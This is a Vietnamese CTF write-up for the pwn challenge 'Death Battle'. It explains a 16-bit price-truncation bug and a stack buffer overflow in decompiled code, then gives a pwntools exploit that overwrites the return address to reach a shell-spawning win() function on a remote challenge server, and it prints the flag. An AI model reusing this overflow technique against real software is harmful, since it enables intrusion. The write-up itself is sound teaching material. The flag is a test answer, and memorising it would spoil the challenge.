---
title: Death Battle
description: ''
date: '2026-12-13T08:23:49.139Z'
categories:
  - Writeup
writeup_group: CTF
writeup_subgroup: WannaGame Freshman 2026
tags:
  - Medium
  - Pwn
cover: 'https://i.pinimg.com/736x/79/f8/12/79f81294cd18d71066a7132da0f7eece.jpg'
math: false
draft: false
author: Hân
---
# Death Battle

## Challenge description
> The crowd is roaring. Your story begins now.

**Author:** Zac
## Solution
![image](/images/post/2026/12/death-battle-1797257077058-esizb.png)
```C++
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int v4; // [rsp+0h] [rbp-10h] BYREF
  __int16 v5; // [rsp+4h] [rbp-Ch]
  __int16 v6; // [rsp+6h] [rbp-Ah]
  __int64 v7; // [rsp+8h] [rbp-8h]

  setvbuf(stdin, nullptr, 2, 0);
  setvbuf(stdout, nullptr, 2, 0);
  v4 = 0;
  v5 = 0;
  v6 = 0;
  puts("========================================");
  puts("          DEATH BATTLE          ");
  puts("========================================");
  puts("Defeat two opponents, claim your reward, and enter the archive.");
  v7 = choose_hero("Defeat two opponents, claim your reward, and enter the archive.");
  tournament(&v4, v7);
  seal_shop(&v4);
  archive(&v4);
  puts("The tournament is over.");
  return 0;
}
```
```C++
__int64 choose_hero()
{
  unsigned int v1; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 i; // [rsp+8h] [rbp-8h]

  puts("\nChoose your champion:");
  for ( i = 0; i <= 1; ++i )
    printf("%zu) %s  (HP: %d, damage: %d)\n", i + 1, (&heroes)[2 * i], dword_402048[4 * i], dword_402048[4 * i + 1]);
  printf("> ");
  fflush(stdout);
  if ( (unsigned int)__isoc99_scanf("%u", &v1) != 1 )
    exit(0);
  if ( !v1 || v1 > 2 )
    exit(0);
  return 16LL * (v1 - 1) + 4202560;
}
```
Về cơ bản, hàm này chỉ là chọn hero và không có lỗi gì cả.
![image](/images/post/2026/12/death-battle-1797254053134-knm0y.png)
```C++
int __fastcall battle(__int64 a1, __int64 a2, const char *a3, int a4, int a5)
{
  int v9; // [rsp+28h] [rbp-8h] BYREF
  int v10; // [rsp+2Ch] [rbp-4h]

  v10 = *(_DWORD *)(a2 + 8);
  printf("\n=== BATTLE %u: %s ===\n", *(unsigned __int16 *)(a1 + 6) + 1, a3);
  while ( a4 > 0 )
  {
    printf("%s HP: %d | %s HP: %d\n", *(const char **)a2, v10, a3, a4);
    puts("1) Attack");
    puts("2) Defend");
    printf("> ");
    fflush(stdout);
    if ( (unsigned int)__isoc99_scanf("%u", &v9) != 1 )
      exit(0);
    if ( v9 == 1 )
    {
      a4 -= *(_DWORD *)(a2 + 12);
      if ( a4 > 0 )
        v10 -= a5;
      puts("You attack!");
LABEL_11:
      if ( v10 <= 0 )
      {
        puts("You have been defeated.");
        exit(0);
      }
    }
    else
    {
      if ( v9 == 2 )
      {
        v10 += a5 / -3;
        puts("You defend and wait for an opening.");
        goto LABEL_11;
      }
      puts("The monster keeps its distance.");
    }
  }
  ++*(_WORD *)(a1 + 6);
  return printf("%s has been defeated.\n", a3);
}
```
Hàm này chỉ đơn giản là một trận game attack defend thôi, cũng không có gì đáng nói.
`++*(_WORD *)(a1 + 6);` ta có thể thấy cái này là số trận đấu, sau khi xong 1 trận thì nó sẽ `++` lên. Vì có 2 trận `battle` nên `*(a1+6) = 2`.
```C++
int __fastcall seal_shop(__int64 gold)
{
  unsigned int seals; // [rsp+14h] [rbp-Ch] BYREF
  __int64 v3; // [rsp+18h] [rbp-8h] BYREF

  v3 = 0;
  puts("\n=== STEWARD'S SHOP ===");
  printf("Gold: %u | Seals: %u\n", *(_DWORD *)gold, *(unsigned __int16 *)(gold + 4));
  puts("The steward offers tournament seals.");
  puts("How many seals do you want to purchase? (1-40)");
  printf("> ");
  fflush(stdout);
  if ( (unsigned int)__isoc99_scanf("%u", &seals) != 1 )
    exit(0);
  if ( !seals || seals > 0x28 )
    return puts("The steward refuses that quantity.");
  record_order(&v3, gold, seals);
  if ( (unsigned int)settle_order(gold, (__int64)&v3) )
    return puts("The steward stamps your order and hands over the seals.");
  else
    return puts("You do not have enough gold.");
}
```
Nó chỉ cho mình mua từ 1-40 seals.
```C++
_WORD *__fastcall record_order(_WORD *a1, __int64 a2, __int16 seals)
{
  __int16 price; // [rsp+24h] [rbp-4h]

  price = market_rate(a2);
  *a1 = 49;
  a1[1] = seals;
  a1[2] = seals * price;
  a1[3] = seals + 257 * *(_WORD *)(a2 + 6);
  return a1;
}
```
```C++
__int64 __fastcall market_rate(__int64 a1)
{
  return 900 * (unsigned int)*(unsigned __int16 *)(a1 + 6) + 1200;
}
```
Như lúc nãy đã nói thì `*(a1+6)` chính là số trận đã `battle`, ở đây là `2`.

=> `price = 900 * 2 + 1200 = 3000`. Vậy mỗi `seals` có giá 3000 golds. Nhưng bài chỉ cho 5000 golds. Tuy nhiên, có một bug ở hàm `record_order` là nó trả về `_WORD (2 bytes)`, nghĩa là `(số seals * 3000) % 0xffff = golds`.
```C++
__int64 __fastcall settle_order(__int64 gold, __int64 a2)
{
  if ( *(_DWORD *)gold < (unsigned int)*(unsigned __int16 *)(a2 + 4) )
    return 0;
  *(_DWORD *)gold -= *(unsigned __int16 *)(a2 + 4);
  *(_WORD *)(gold + 4) += *(_WORD *)(a2 + 2);
  return 1;
}
```
Hàm này để check xem mình có vượt ra khỏi số golds không.
```C++
int __fastcall archive(__int64 a1)
{
  _BYTE ptr[76]; // [rsp+10h] [rbp-50h] BYREF
  int v3; // [rsp+5Ch] [rbp-4h]

  puts("\n=== THE CHAMPION'S ARCHIVE ===");
  printf("Seals: %u / 20\n", *(unsigned __int16 *)(a1 + 4));
  if ( *(_WORD *)(a1 + 4) <= 19u )
    return puts("The archive remains sealed.");
  puts("The archive opens.");
  puts("Write your champion's inscription:");
  fflush(stdout);
  do
    v3 = getchar();
  while ( v3 != 10 && v3 != -1 );
  fread(ptr, 1u, 0x68u, stdin);
  return puts("Your inscription has been recorded.");
}
```
Như ta có thể thấy thì `ptr` có kích thước `76 bytes` nhưng `fread` được nhập `0x68 bytes` và `Canary` tắt => buffer overflow.
```C++
void __noreturn win()
{
  puts("\n[+] The champion's seal has been accepted.");
  puts("[+] Welcome to the hidden arena.");
  fflush(stdout);
  system("/bin/sh");
  _exit(0);
}
```
Ta thấy có hàm `win` và `PIE` tắt nên có thể overwrite `saved_rip` thành hàm `win` và lấy được shell.

Nhưng muốn tới được chỗ buffer overflow thì phải hoàn thành được điều kiện `số seals > 20` và `(số seals * 3000) & 0xffff < 5000`. Ta thấy `số seals` bằng `22` hoặc `23` là thỏa điều kiện trên.
```Python
#!/usr/bin/env python3
from pwn import *
context.binary = exe = ELF('./arena')
# context.log_level = "debug"
p = process(exe.path)
p = remote("45.122.249.68", 10391)
p.sendlineafter(b"> ", b"1")
p.sendlineafter(b"> ", b"1")
p.sendlineafter(b"> ", b"1")
p.sendlineafter(b"> ", b"1")
p.sendlineafter(b"> ", b"1")
p.sendlineafter(b"> ", b"1")
p.sendlineafter(b"> ", b"1")
p.sendlineafter(b"> ", b"22")
payload = flat(
    b"a"*88,
    exe.sym['win'] + 4
)
payload = payload.ljust(0x68, b"\x00")
p.sendafter(b"Write your champion's inscription:", payload)
p.interactive()
```
![image](/images/post/2026/12/death-battle-1797257343646-ib0on.png)
flag: `W1{th3_l4st_ch4mp10n_st4nds}`
